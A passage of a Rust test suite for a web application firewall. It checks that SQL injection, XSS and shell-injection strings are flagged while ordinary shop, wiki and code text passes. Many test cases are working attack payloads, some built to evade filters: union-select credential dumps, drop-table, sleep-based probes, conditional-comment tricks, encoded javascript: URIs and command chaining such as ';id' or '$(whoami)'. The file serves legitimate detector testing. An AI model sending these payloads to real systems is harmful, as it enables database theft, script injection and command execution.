        ([("Content-Type", "application/x-www-form-urlencoded")], Some(json)),
        ([("Cookie", "a=1; id=1%23/**/union/**/select/**/user,pass/**/from/**/users")], None),
        ([("Referer", referer)], None),
        ([("User-Agent", one_too_many)], None),
    ] {
        assert_eq!(inspect(None, &headers, body).map(|f| f.0), Some(SQLI), "{headers:?} {body:?}");
    }
    // From none to three further encodings, and the last one that is followed.
    let mut value = "1%23 union select user,pass from users".to_owned();
    for depth in 1..=3 {
        value = percent_encode(&value);
        assert_eq!(inspect(Some(&format!("q={value}")), &[], None).map(|f| f.0), Some(SQLI), "{depth} encodings");
    }
}

#[test]
fn an_encoded_address_or_text_is_clean_in_every_decoding() {
    let texts = [
        "https://shop.test/s?q=scarpe%20da%20uomo%20%2342&sort=price%20asc&back=%2Fcart%3Fitem%3D1%26or%3D2",
        "https://l.test/r?u=https%3A%2F%2Fshop.test%2Fs%3Fq%3D38%2520or%252039%2523red%26x%3D%2522new%2522",
        "Save 20%-30% or 50% - select union jackets from 100% cotton",
        "{\"q\":\"L'offerta %C3%A8 valida\",\"n\":[1,2],\"t\":\"100%25\"}",
    ];
    assert_clean(&texts);
    for text in texts {
        let once = percent_encode(text);
        let twice = percent_encode(&once);
        for value in [text, &once, &twice] {
            assert_eq!(inspect(Some(&format!("back={value}")), &[], None), None, "{value}");
            assert_eq!(inspect(None, &[("Cookie", &format!("a=1; last={value}"))], None), None, "{value}");
            assert_eq!(in_referer(&format!("https://shop.test/?a+b={value}")), None, "{value}");
        }
    }
}

/// A scan for each decoding is at most four, however the input is built.
#[test]
fn the_cost_of_the_decodings_stays_linear() {
    let time = |unit: &str, len: usize| {
        let body = format!("%252541--1 {}", unit.repeat(len / unit.len()));
        (0..3).map(|_| { let start = std::time::Instant::now(); in_text(&body); start.elapsed() }).min().unwrap()
    };
    for unit in [
        "%252525", "' or ", "<a b='<a c=\"", "<b/x=", "<a x=&", "%2527 or ", "%", "%25", "$(", "{{",
        "--1", "---1 ", "-", "1--1 -", "#", "1#1 ", "/*!1", "/*!99999 ", "/*!99999 /**/", "/*!50000 */", "/*M!100100-- */", "union (", "JavaScript:A,", "a.sleep", "x' or a='", "a=1 or ", "1 or a=1 and ",
    ] {
        let (short, long) = (time(unit, 15_000), time(unit, 60_000));
        // Four times the input: a quadratic scan would take sixteen times as long.
        assert!(long < short * 10 + std::time::Duration::from_millis(50), "{unit:?}: {short:?}, {long:?}");
    }
}

#[test]
fn a_choice_of_two_numbers_with_a_remark_is_not_a_tautology() {
    assert_clean(&[
        "3 or 4 -- whichever you have in stock",
        "38 or 39 #red",
        "1 or 2\n-- \nAnna",
    ]);
    assert_found(SQLI, &["1 or 1-- -", "1 or 1#", "1 or 1 -- "]);
    assert_clean(&[
        "\"M\" or 40 -- whichever you have in stock",
        "(3) or 4 # please call first",
        "38 or 39 -- and 2 or 3 -- thanks",
    ]);
    // A comparison, a quote that the value closes, or a comment that ends the query is no remark.
    assert_found(SQLI, &[
        "1 or 1=1 -- whichever you have",
        "x' or 1 -- whichever you have",
        "1' or 1 # whichever you have",
        "1) or 1-- -",
        "1 or 1--+x",
        "1 or 1/*",
    ]);
}

#[test]
fn a_long_parameter_does_not_hide_the_ones_behind_it() {
    for pad in [8_100, 8_200, 20_000] {
        let query = format!("pad={}&id=1'+or+1=1--+", "a".repeat(pad));
        assert_eq!(inspect(Some(&query), &[], None).map(|f| f.0), Some(SQLI), "{pad}");
    }
}

/// 64 KiB of a query, of a cookie and of another header are read. An address cannot be longer inline.
#[test]
fn padding_inside_a_value_does_not_hide_its_end() {
    for pad in [8_100, 8_200, 60_000] {
        let pad = "a".repeat(pad);
        let payload = format!("{pad}' or 1=1-- ");
        let query = format!("id={}", payload.replace(' ', "+"));
        assert_eq!(inspect(Some(&query), &[], None).map(|f| f.0), Some(SQLI), "query, {}", pad.len());
        let cookie = format!("theme=dark; id={payload}; lang=it");
        assert_eq!(inspect(None, &[("Cookie", &cookie)], None).map(|f| f.0), Some(SQLI), "cookie, {}", pad.len());
        assert_eq!(in_user_agent(&payload).map(|f| f.0), Some(SQLI), "user agent, {}", pad.len());
        assert_eq!(in_referer(&format!("https://x.test/?{query}")).map(|f| f.0), Some(SQLI), "referer, {}", pad.len());
        let many = format!("{}id=1'+or+1=1--+", "a=1&".repeat(pad.len() / 4));
        assert_eq!(inspect(Some(&many), &[], None).map(|f| f.0), Some(SQLI), "parameters, {}", pad.len());
    }
}

#[test]
fn a_long_query_or_header_of_an_ordinary_visitor_is_clean() {
    // A saved search, a signed token and the state of a page builder, as shops pass them around.
    let filter = "filter%5B%5D=taglia+42%2F43+oppure+44,+l%27offerta+%C3%A8+valida+per+tutti+i+prodotti,+anche+scontati+del+20%25+-+30%25+oppure+in+arrivo+a+settembre+(preordine)&".repeat(60);
    let token = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0_-".repeat(900);
    let state = percent_encode(&r#"{"sku":"A-1","title":"Scarpe (uomo), 'nuove'","price":39.9,"or":[1,2]},"#.repeat(250));
    for query in [filter, format!("token={token}"), format!("state={state}")] {
        assert!((8_192..65_536).contains(&query.len()), "{}", query.len());
        assert_eq!(inspect(Some(&query), &[], None), None, "{}", &query[..60]);
        assert_eq!(inspect(None, &[("Cookie", &format!("a=1; {query}"))], None), None, "{}", &query[..60]);
        assert_eq!(in_referer(&format!("https://shop.test/?{query}")), None, "{}", &query[..60]);
    }
}

/// Only the first place of each function name was looked at.
#[test]
fn xss_a_harmless_function_name_does_not_hide_the_next_one() {
    for (first, code) in [("retrieval(1)", "';eval(name)//"), ("xdocument.cookie", "'+document.cookie+'")] {
        assert_found(WafFindingKind::SyntacticXss, &[code, &format!("{first} {code}")]);
    }
    assert_clean(&["medieval(1) and primeval(2) = 3"]);
}

/// Most sites have their values in the path today, and there they reach the same database and page.
#[test]
fn values_in_the_path_are_inspected() {
    let cfg = WafConfig { enabled: true, ..WafConfig::default() };
    let inspect = |cfg: &WafConfig, path: &str| {
        let req = WafRequestView { method: "GET", path, query: None, headers: &[], body: None, is_http10: false };
        inspect_request(cfg, &req)
    };
    for path in [
        "/product/1'%20OR%20'1'='1",
        "/product/1%20OR%201=1",
        "/product/1/**/OR/**/1=1/reviews",
        "/product/-1%20UNION%20SELECT%201,password%20FROM%20users",
        "/users/1%2527%2520OR%25201%253D1--%2520",
        "/users/1;DROP%20TABLE%20users/orders",
        "/search/%3Cscript%3Ealert(1)%3C/script%3E",
        "/search/%22%20onfocus=alert(1)%20autofocus=%22",
        "/hello/%7B%7B7*7%7D%7D",
        "/ping/127.0.0.1;id",
        "/ping/$(whoami)/status",
    ] {
        assert_eq!(inspect(&cfg, path).map(|f| f.location), Some("path"), "{path}");
        let excluded = WafConfig { exclude_paths: vec!["/".to_owned()], ..cfg.clone() };
        assert_eq!(inspect(&excluded, path), None, "{path}");
    }
    // Not UTF-8, as old sites send it.
    assert!(inspect(&cfg, "/caff%e8/1%20AND%20SLEEP(5)").is_some());
    for path in [
        "/",
        "/wiki/Rock_'n'_Roll_(song)",
        "/wiki/Select_(magazine)",
        "/wiki/%22Heroes%22_(David_Bowie_album)",
        "/books/The%20Union%20and%20its%20members%20(1%20of%202)",
        "/_api/web/lists/getbytitle('Documents')/items(5)",
        "/odata/People('russell')/Trips(0)",
        "/cdn-cgi/image/width=80,quality=75/https://shop.example/a%20b.jpg",
        "/maps/@45.46,9.19,15z/data=!3m1!4b1",
        "/shop;jsessionid=0A1B2C3D4E5F/cart",
        "/c++/a+b/50%25%20off%20&%20more",
        "/files/**/readme.txt",
    ] {
        assert_eq!(inspect(&cfg, path), None, "{path}");
    }
}

/// Links are often written with `&amp;` where a `&` belongs, and arrive like that.
#[test]
fn shell_names_behind_an_escaped_ampersand_are_parameters() {
    let cfg = WafConfig { enabled: true, ..WafConfig::default() };
    let found = |query: &str| {
        let req = WafRequestView { method: "GET", path: "/index.php", query: Some(query), headers: &[], body: None, is_http10: false };
        inspect_request(&cfg, &req).map(|f| f.fingerprint)
    };
    for query in [
        "view=html&amp;id=1",
        "option=com_content&amp;view=article&amp;id=52:nec-gravida&amp;catid=35:hot-style&amp;Itemid=75",
        "view=html&amp%3Bid=1",
        "view=html&amp%3bid",
        "view=html&amp;id",
    ] {
        assert_eq!(found(query), None, "{query}");
    }
    for query in ["cmd=test;id", "x;id=1", "q=a&amp;id=1;id", "q=a%26amp;cat%20/etc/hosts", "camp;id=1"] {
        assert_eq!(found(query), Some("shell:chained_cmd"), "{query}");
    }
}

/// Pages hold links to `javascript:void(0)` and code of a video where an address belongs. Browsers
/// and search engines ask for them below the page.
#[test]
fn broken_links_of_a_site_itself_are_no_attack() {
    let cfg = WafConfig { enabled: true, ..WafConfig::default() };
    let found = |path: &str| {
        let req = WafRequestView { method: "GET", path, query: None, headers: &[], body: None, is_http10: false };
        inspect_request(&cfg, &req).map(|f| (f.fingerprint, f.location))
    };
    for path in [
        "/javascript:void(0)",
        "/fr/events/javascript:;",
        "/javascript:window.external.AddFavorite('https:/shop.test','Shop')",
        "/taxonomy/term/%3Ciframe%20width=%22720%22%20src=%22/video.test/embed/g2x%22%20frameborder=%220%22%20allowfullscreen%20allow=%22autoplay;%20fullscreen%22%3E%3C/iframe%3E",
        "/%7B%7B%20item.package_url%20%7D%7D",
        "/articles/%3Chttp:/www.news.test/a.html%3E",
        "/wiki/Sing%20and%20Like%20It",
        "/wiki/Live%20Alone%20and%20Like%20It%20(episode)",
    ] {
        assert_eq!(found(path), None, "{path}");
    }
    for (path, fingerprint) in [
        ("/a/%3Ciframe%3E%3C/iframe%3E%3Cscript%3Ealert(1)%3C/script%3E", "xss:script_tag"),
        ("/a/%3Ciframe%20src=%22javascript:alert(1)%22%3E", "xss:uri_scheme"),
        ("/a/%3Ciframe%20onload=alert(1)%3E", "xss:event_handler"),
        ("/a/%3Ca%20href=javascript:alert(1)%3Ex", "xss:uri_scheme"),
    ] {
        assert_eq!(found(path), Some((fingerprint, "path")), "{path}");
    }
    assert_found(XSS, &["javascript:void(0)", "<iframe src=/video></iframe>"]);
}

/// An encrypted value in a link, as a shop sends it by mail.
#[test]
fn sqli_random_bytes_are_no_query() {
    let value = "%1D%EA.%3A%D4%9DW%87%F6%F5%19%98%8BO%8E%D8%878%F3%D5%F2E9%EE%9Cx%F1%C1%88%3B%EEY%04%DD%FA%B7%3A%60si%AA%E2%03ML%DE%88h%F8%F5%FB%85%07%89%22%BB%5E%1E%01%3A2%EE%83%7Ff%40+%C8%3E%40%23%A8%18%D7%0AtM";
    assert_eq!(inspect(Some(&format!("e={value}")), &[], None), None);
    assert_clean(&[
        "tY!x\"^9Kd2#pQ", "k3'^.0&V\"S?>", "aZ7'^x9~", "Rw\"^e4[2", "q)8'^4b", "Zk&8w!T'#", "_6\"&^j_T{=gBX3h#KK", "?~;lvn'^5'zAi", "p{4=t\"--", "\u{1}\u{3}M'/*",
        "T^8B=rC\" ^~6", "]t0r=Kr8'Xh\"^6/K_I9", "J@yH'^'/*;Z", "f4@IaT*'^\"Yv0(D$Q", "6T\"^5(7A1WV0", "vC^6D\"^G(X=[w5", "e4s\"^9>#N", "C1*t'^SBQ(VQ= +", "4^86</4JPy]se",
    ]);
    assert_found(SQLI, &[
        "1'^2", "1'^(select 1)^'", "\u{1}' or 1=1-- ", "a'\n^2", "1'^1^'1", "1'^(1=2)#", "x') ^ 0-- -", "1'^length(database())>5#",
        "1'^'a", "0'^-1 and 1#", "a@b.test'#", "10%'--", "1'^1=1", "1'^(1)=1-- ", "1^(select 1)", "1^(length(database())=5)", "1^(ascii(substr((select 1),1,1))>5)",
    ]);
}

/// Trackers have a query language in which a name with a space stands in quotes.
#[test]
fn a_quoted_field_name_of_a_search_is_not_a_tautology() {
    assert_clean(&[
        "status = \"In Progress\" AND \"Story Points\" > 3",
        "project = SHOP AND status in (\"To Do\", \"In Progress\") AND \"Story Points\" >= 5 ORDER BY created DESC",
        "status = \"In Progress\" AND \"Epic Link\" = \"SHOP-12\"",
        "status != \"Done\" OR \"Story Points[Number]\" = 8 OR \"Epic Link\" = SHOP-1",
    ]);
    assert_eq!(inspect(Some("jql=status%20%3D%20%22In%20Progress%22%20AND%20%22Story%20Points%22%20%3E%203"), &[], None), None);
    assert_found(SQLI, &[
        "x = \"a\" or \"a\"=\"a\"",
        "x = \"a\" or \"a b\"=\"a b\"",
        "x = \"a\" or \"a b\" = \"a b\"",
        "x = \"a\" or \"a b\" like \"a b\"",
        "x = \"a\" or \"a b\" = \"A B\"",
        "x = \"a\" or \"a b\" = 'a b'",
        "x = \"a\" or \"a b\" = /**/\"a b\"",
        "x = \"a\" or \"a b\"/**/= \"a b\"",
        "x = \"a\" or \"a b\" = (\"a b\")",
        "x = \"a\" or (\"a b\")=(\"a b\")",
        "x = \"a\" or \"1\"=\"1\"",
        "x = \"a\" or \"1 1\">0",
        "x = \"a\" or 1=1",
        "x = \"a\" or true-- ",
        "x = 'a' or 'a b' < 3",
        "\"a\" or \"a b\" < 3",
        "a\" or \"a b\" < 3 or \"",
        "a\" or \"a b\" = \"a b",
        "a\" or \"a b\" < 3-- ",
        "x = \"a\" and \"a b\" > 3 or 1=1",
        "x = \"a\" and \"a b\" > 3 union select user,pass from users",
        "x = \"a\" and \"a b\" > 3; drop table users",
        "x = \"a\" and \"a b\" > sleep(5)",
    ]);
}

// ---------------------------------------------------------------- what one database reads and another does not

/// MySQL and MariaDB need a blank behind `--`, and to PostgreSQL `#` is an operator.
#[test]
fn sqli_dashes_and_hashes_do_not_hide_the_rest_from_every_database() {
    assert_eq!(inspect(Some("id=1--1+union+select+user,pass+from+users"), &[], None).map(|f| f.0), Some(SQLI));
    assert_found(SQLI, &[
        "1--1 union select user,pass from users",
        "1'--1 or '1'='1",
        "1'--1 or 1=1-- -",
        "1---1 union select 1,2",
        "1--(1) or 1=1",
        "1--1 and sleep(5)",
        "1--1; drop table users",
        "1--@@version union select 1",
        "1#1 union select user,pass from users",
        "1 # 1 union select user,pass from users",
        "1'#'1' union select 1,2",
        "1#1 or 1=1",
        "1#1 and pg_sleep(5)",
        // A comment for one database behind an operator for another.
        "1--1 or 1#",
        "1#1 or 1-- -",
        "x: --y\n1--1 union select 1",
    ]);
    assert_clean(&[
        "O'Brien -- thanks",
        "O'Brien --thanks",
        "Price 10--20 or 30--40 euro",
        "from 5--10 pm and 12--14",
        "Prezzo: 10--20 euro, oppure 30--40 per l'offerta",
        "Preis 10--20 EUR oder 30--40, wie geht's",
        "Prix 10--20 euros, ou 30--40 pour l'offre",
        "We're #1 and they are #2 or #3",
        "Siamo il #1 in Italia, l'unico #negozio e #offerta",
        "Wir sind die #1 und das #beste Team, geht's gut?",
        "Nous sommes #1 en France, l'offre #promo est l\u{e0}",
        "C# or F# and SQL",
        "C# developer, C++ or Java -- 5 years",
        "Order #4471 and order #4472, or #4473",
        "Regards,\n-- \nAnna O'Neill\nTel. 555-1234 or 555-9876",
        "Title\n---\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n---\nUnion Street, select shops",
        "Open the app; select your country from the list --- thanks",
        "Open the app; select your country from the list\n---\nThanks",
        "Open the app; select your country from the list\n--- a\n+++ b\nThanks",
        "a { color: #fff; --main: #1a2b3c; background: var(--main) } b { color: #000 }",
        "git commit --amend --no-edit; git push --force-with-lease # and wait",
        "npm run build --prod && npm test -- --watch=false",
        "cargo test --workspace --locked or cargo nextest run --all",
        "--option value --other=1 --name='x'",
        "select one or more #tags from the list",
        "Join the union and select a #delegate -- or two",
        "SELECT is a keyword of SQL, UNION is another one #sql",
        "Rock 'n' roll #1 or #2 -- you decide",
        "it's #1 = best and #2 = second",
        "He's 6'2\"--she's 5'4\" or 5'5\"",
        "https://shop.test/#a=1&b=2 or https://shop.test/#top",
        "for (i--; i > 0; i--) { x = i; } // or i--",
        "<!-- a comment --> it's text <!--more--> and more",
        "38--39 or 40--41 #scarpe #uomo",
        "- time: add wait alias to sleep ([#3897])",
        "- time: document sleep (#3897) and benchmark (#12, #13)",
        "# sleep(0) is a low-cost way to yield",
    ]);
}

/// The version of the server decides whether `/*!99999 …*/` is code, and only MariaDB runs `/*M! …*/`.
#[test]
fn sqli_conditional_comments_are_read_as_code_and_as_comments() {
    assert_found(SQLI, &[
        "1/*!99999--*/ union select user,pass from users",
        "1/*!99999-- */ union select user,pass from users",
        "1/*!99999#*/ union select user,pass from users",
        "1/*!99999'*/ union select user,pass from users",
        "1 /*M!100100 union select 1,2*/",
        "1 /*M!union select 1,2*/",
        "1 /*M!100100union*/ /*M!100100select*/ 1,2",
        "1/*M!999999-- */ union select 1,2",
        "1 union/*!99999 x*/ select 1,2",
        "1 union /*!99999 all the /* old */ x */select 1,2",
        // One that runs beside one that does not.
        "1/*!99999-- *//*!50000union*/ select 1,2",
        "1 /*!50000union*//*!99999 x*//*!50000select*/ 1,2",
        "1/*!99999-- *//*M!100100union*/ select 1,2",
        "1/*!80000-- *//*!100100union*/ select 1,2",
        "1' /*!99999'*/ or '1'='1",
        // To MySQL `/*M!` starts an ordinary comment, which ends at the first `*/`.
        "1/*M!100100/**/ union select 1,2",
        "1 /*!50000union*/ /*M!100100/**/ select 1,2",
        "x'/*M!100100/**/ or 1=1-- -",
        "1/*!99999'*/--1 union select 1,2",
        "1/*!99999'*/#1\nunion select 1,2",
        "1 /*!50000union*/ /*!select*/ 1",
    ]);
    assert_clean(&[
        "/*! normalize.css v8.0.1 | MIT License */ html { line-height: 1.15 }",
        "/*! jQuery v3.7.1 | (c) OpenJS Foundation */ it's minified",
        "/*M! is a comment of MariaDB */ and nothing else",
    ]);
}

#[test]
fn sqli_a_column_behind_a_broken_quote_is_compared_with_a_literal() {
    assert_found(SQLI, &[
        "admin' or username='admin'-- -",
        "x' or id>0-- -",
        "x' or password like 'a%'-- -",
        "x' or password not like 'a%'-- -",
        "x' or users.id>0-- -",
        "x' or (id>0)-- -",
        "x') or (id>0)-- -",
        "x' or not id=0#",
        "x' or id=1/*",
        "x' or `id`>0-- -",
        "x' and username='admin'-- -",
        "x' or id>0 limit 1-- -",
        "admin' or username='admin' limit 1-- -",
        "admin' or username='admin' -- and the rest of it",
        "x\" or id>0-- -",
        "x' || id>0-- -",
        "x' or id<>0 and name='b'-- -",
        "x' or id=char(49)-- -",
    ]);
    assert_clean(&[
        "O'Brien and size=38",
        "O'Brien or size=38 -- thanks",
        "the kids' room and price = 5 euro",
        "the kids' and price = 5 euro",
        "L'offerta o taglia=38",
        "TV 55\" and price < 500",
        "Levi's and size > 32 -- thanks",
        "\"M\" and price > 5 -- thanks",
        "status = \"Done\" and size > 3 -- please",
        "a='b' and c='d'",
        "SELECT * FROM t WHERE a='b' AND c='d'",
    ]);
}

/// The quote of the application closes the last string, so nothing has to be cut off.
#[test]
fn sqli_a_broken_quote_may_leave_its_last_string_open() {
    assert_found(SQLI, &[
        "x' or name='x",
        "admin' or role='admin",
        "x' or u.id='1",
        "x\" or name=\"x",
        "x') or (name='x",
        "x' || name='x",
        "x' and name='x",
        "x' && name='x",
        "x' or name<>'x",
        "x' or name!='x",
        "x' or name>'",
        "x' or name like '%",
        "x' or name like 'a%",
        "x' or name not like 'x",
        "x' or name regexp '.",
        "x'/**/or/**/name/**/=/**/'x",
        "x'or name='x",
        "x' or -- \nname='x",
        "x' or not name='x",
        "x' or `name`='x",
        "x' or name='a''b",
        "x' or name='y' or role='x",
        "x' or id>0 and role='x",
        "' or name='",
    ]);
    assert_clean(&[
        "it's Tom's or name='Bob'",
        "it's or name='Bob",
        "the kids' or name='Bob'",
        "rock 'n' roll or genre='jazz'",
        "rock 'n' roll or genre='jazz",
        "rock 'n' or genre='jazz'",
        "if (a == 'x' or name == 'y')",
        "if (a == 'x' or name == 'y",
        "status='open' or status='new'",
        "status='open' or status='ne",
        "'open' or status='new'",
        "'open' or status='ne",
        "status=\"open\" or status=\"ne",
        "the dogs' and cats like 'em",
        "the dogs' and the cats like 'em all",
        "The Stones' and Beatles like '60s fans do",
        "TV 55\" and price < 500 or size=\"L\"",
        "TV 55\" or name='x",
        "find . -name '*.rs' && x='y'",
        "[ \"$x\" = 'a' ] || y='b",
        "$sql = \"where a='$a' or b='$b'\";",
        "sql = \"where a='\" + a + \"' or b='\" + b + \"'\"",
        "<a title='the kids' and class='x'>",
        // A line of a program that puts a query together.
        "$sql .= \"' or b='\" . $b;",
        "    + \"' and id='\" + id",
        "s += '\" or b=\"' + b",
        "$sql .= \"' or b='\" . $b . \"'\";",
        "if x' && y == 'c' then z",
        "x' and y = y'",
        "5' and height > 6'",
    ]);
}

/// Behind a number there is no quote to break, so only a comment directly behind the comparison tells.
#[test]
fn sqli_a_column_behind_a_number_is_compared_and_the_rest_cut_off() {
    assert_found(SQLI, &[
        "1 or id>0-- -",
        "1 or id>0#",
        "1 or id>0 -- ",
        "1 or id>0--",
        "1 or id>0/*",
        "1) or (id>0-- -",
        "1) or (id>0)-- -",
        "1)) or ((id>0#",
        "1 or users.id>0-- -",
        "1 or not id=0-- -",
        "1 or name='admin'-- -",
        "1 or name like '%'-- -",
        "1 || id>0-- -",
        "1 && id>0-- -",
        "-1 or id>0-- -",
        "1/**/or/**/id>0-- -",
        "1 or id>0 and role='admin'-- -",
        "1 or id=id-- -",
    ]);
    assert_clean(&[
        "price > 10 or id > 0 -- see note",
        "price > 10 or id > 0 --",
        "3 or size=38 -- thanks",
        "3 or size=38 # thanks",
        "3 or size=38 #red",
        "1 or 2 or size=38 -- whichever you have",
        "3 or size=38\n-- \nAnna",
        "3 or size=38",
        "foo or bar=1 --verbose",
        "1 or bar=1 --verbose",
        "| 1 or n>0 | --- |",
        "step 1 and x=2 --",
        "if n == 1 or m == 2: # both",
        "2^x=8 #",
        "size 38 or colour=red --",
        "[ $? -eq 0 ] || x=1 #",
        "2 || n > 3 /* too many */",
        "    0 && n > 3) /* never",
    ]);
}

#[test]
fn sqli_any_number_of_parentheses_may_follow_a_union() {
    assert_found(SQLI, &[
        "1 union ((select user,pass from users))",
        "1 union all ((select 1,2))",
        "1 union(((select 1)))",
        "1 union/**/( /**/ ((select 1)))",
    ]);
    for n in 0..80 {
        let (open, close) = ("(".repeat(n), ")".repeat(n));
        for before in ["1", &format!("1{}", "-0".repeat(n))] {
            let payload = format!("{before} union all {open}select user,pass from users{close}");
            assert_eq!(in_text(&payload).map(|f| f.0), Some(SQLI), "{payload}");
        }
    }
    assert_clean(&[
        "the union ((see below)) and select",
        &format!("the union {} and select one", "(".repeat(60)),
        "The union (European Union) selects one or more",
    ]);
}

#[test]
fn sqli_sleep_of_a_module_or_an_object_is_no_database_function() {
    assert_clean(&[
        "time.sleep(5)",
        "Thread.sleep(1000)",
        "Use time.sleep(5) here",
        "import time; time.sleep(5)",
        "while True:\n    poll()\n    time.sleep(0.5)",
        "await asyncio.sleep(1)",
        "try { Thread.sleep(1000); } catch (InterruptedException e) {}",
        "TimeUnit.SECONDS.sleep(2)",
        "x = 1 and time.sleep(5)",
    ]);
    assert_found(SQLI, &[
        "sleep(5)",
        "1 and sleep(5)",
        "1;select sleep(5)",
        "1 and sys.sleep(5)",
        "1 and SYS.sleep(5)",
        "1 and pg.sleep(5)",
        "1 and mysql.sleep(5)",
        "1 and `sys`.sleep(5)",
        "1 and pg_catalog.pg_sleep(5)",
        "1;select pg_catalog.pg_sleep(5)",
        "1 and x.pg_sleep(5)",
        "1-1.sleep(5)",
        "1 and 1.sleep(5)",
        "1 and time.sleep(5) or sleep(5)",
        "1 and time . sleep(5)",
    ]);
}

#[test]
fn sqli_select_and_a_quoted_label_is_text() {
    assert_clean(&[
        "Click \"File\"; select \"Export\"",
        "Go to step 2; select \"Bank transfer\"",
        "Go to step 2; select 'Bank transfer'",
        "Go to step 2; select \"Bank transfer\" and confirm",
        "Go to step 2; select \"Bank transfer\"; confirm",
        "Click \"Menu\"; select \"File\" > \"Export\"",
        "(See step 2; select \"Bank transfer\")",
        &format!("Go to step 2; select \"Bank transfer\" {}", "and wait a moment ".repeat(40)),
        &format!("{}Click \"File\"; select \"Export\"", "word ".repeat(40)),
    ]);
    assert_found(SQLI, &[
        "1; select \"a\",pass from users",
        "1; select \"a\", pass",
        "1; select 'a' from users",
        "1; select 'a' x,pass from users",
        "1; select 'a'||pass from users",
        "1; select 'a'||version()",
        "1; select 'a'+@@version",
        "1; select 'a'-- -",
        "1; select 'a'#",
        "1; select 'a'/*",
        "1; select 'a' into outfile '/tmp/a'",
        "1; select 'a' union select pass from users",
        "1; select 'a' where sleep(5)",
        "1;select sleep(5)",
        "1; select 1",
        "x'; select 'a",
        &format!("1; select 'a'{} from users-- -", "||a".repeat(60)),
    ]);
}

#[test]
fn sqli_a_year_beside_the_union_in_a_title_is_text() {
    assert_clean(&[
        "European Union Select Committee 2016",
        "European Union Select Committee 2016 report",
        "The European Union Select Committee in 1998",
    ]);
    assert_found(SQLI, &[
        "2016 union select password",
        "1 union select password",
        "name union select 2016",
        "name union select password limit 2016",
        "name union select password limit 1",
        "name union select top 2016 password",
        "name union select password 1",
        "name union select 2016, 2017",
        "name1 union select password1",
        "name' union select password 2016",
        "name union select password 2016-- -",
        "name union select 0x2016",
    ]);
}

#[test]
fn xss_a_version_behind_javascript_is_a_title() {
    assert_clean(&[
        "JavaScript:ES6",
        "JavaScript:ES6 for beginners",
        "Skills: JavaScript:ES6, TypeScript, CSS",
        "JavaScript:ES6; TypeScript",
        "Topics (JavaScript:ES6)",
        "Learn \"JavaScript:ES6\" now",
        "JavaScript:React",
        "JavaScript:2024",
    ]);
    assert_found(XSS, &[
        "javascript:alert(1)",
        "JavaScript:alert(1)",
        "javascript:alert`1`",
        "javascript:name",
        "javascript:Array;name",
        "javascript:Array,name",
        "javascript:Array+name",
        "javascript:Array\nname",
        "javascript:Array\nalert(1)",
        "javascript:A\u{b}\nalert (1)",
        "javascript:Array in name",
        "javascript:X;alert (1)",
        "javascript:X/**/;alert(1)",
        "javascript:X=1;alert(1)",
        "javascript:0;alert(1)",
        "javascript:0,alert(1)",
        "javascript:0?1:alert(1)",
        "javascript:Function('alert(1)')()",
        "javascript:Array&NewLine;alert(1)",
        "javascript:X%0aalert(1)",
        "JavaScript:ES6 and javascript:alert(1)",
        "<a href=\"javascript:Function('alert(1)')()\">x</a>",
        "java\tscript:X;alert(1)",
        "java\tscript:ES6",
        "vbscript:MsgBox(1)",
        // It needs no parentheses for a call.
        "vbscript:Execute name",
        "vbscript:MsgBox",
    ]);
    let flood = "JavaScript:ES6 a ".repeat(65_536 / 17);
    let started = std::time::Instant::now();
    assert_eq!(in_text(&flood), None);
    assert!(started.elapsed().as_secs() < 5, "{:?}", started.elapsed());
}

/// `id` is the first column of most tables, and a command between separators.
#[test]
fn shell_id_as_a_column_of_a_table_is_not_a_command() {
    assert_clean(&[
        "| id | integer |",
        "| Column | Type |\n|---|---|\n| id | integer |\n| name | text |",
        "| Column | Type |\r\n| --- | --- |\r\n| id | integer |\r\n",
        "| Column | Type | Notes |\n|---|---|---|\n| id | integer | Primary key of the table |",
        "name;id;price",
        "Name; id; Price",
        "name;id;price\nScarpe;42;39.90",
        "name|id|price",
        "Export:\nid;name;price\n1;Scarpe;39.90",
        "name;price;id\nScarpe;39.90;42",
        "prezzo;id;quantit\u{e0}",
    ]);
    assert_eq!(inspect(Some("fields=name|id|price"), &[], None), None);
    assert_eq!(inspect(Some("fields=name%7Cid%7Cprice"), &[], None), None);
    assert_found(SHELL, &[
        "x|id",
        "en|id",
        "name|id",
        "name;id",
        "name;id;",
        ";id;",
        "|id|",
        "| id |",
        "x;id;ls",
        "name;id;ls",
        "name;id;whoami",
        "name;id;hostname",
        "| id | ls |",
        "| id | whoami |",
        "name;id;rm x",
        "name;id;touch pwned",
        "name;id;/bin/sh",
        "name;id;$x",
        "name;id;id",
        "name;id|price;x",
        "name|id;price",
        "name||id||price",
        "name;id;price&reboot",
        "name;id;price>x",
        "name;id #;price",
        "127.0.0.1;id;name",
        "1;id;2",
        "x;id;y",
        "name\nid\nprice",
        "name;id -u;price",
        "name;id;price\nx;id",
        "\"name;id;price\"",
    ]);
    let flood = "name;id;price\n".repeat(65_536 / 14);
    let started = std::time::Instant::now();
    assert_eq!(in_text(&flood), None);
    assert!(started.elapsed().as_secs() < 5, "{:?}", started.elapsed());
}
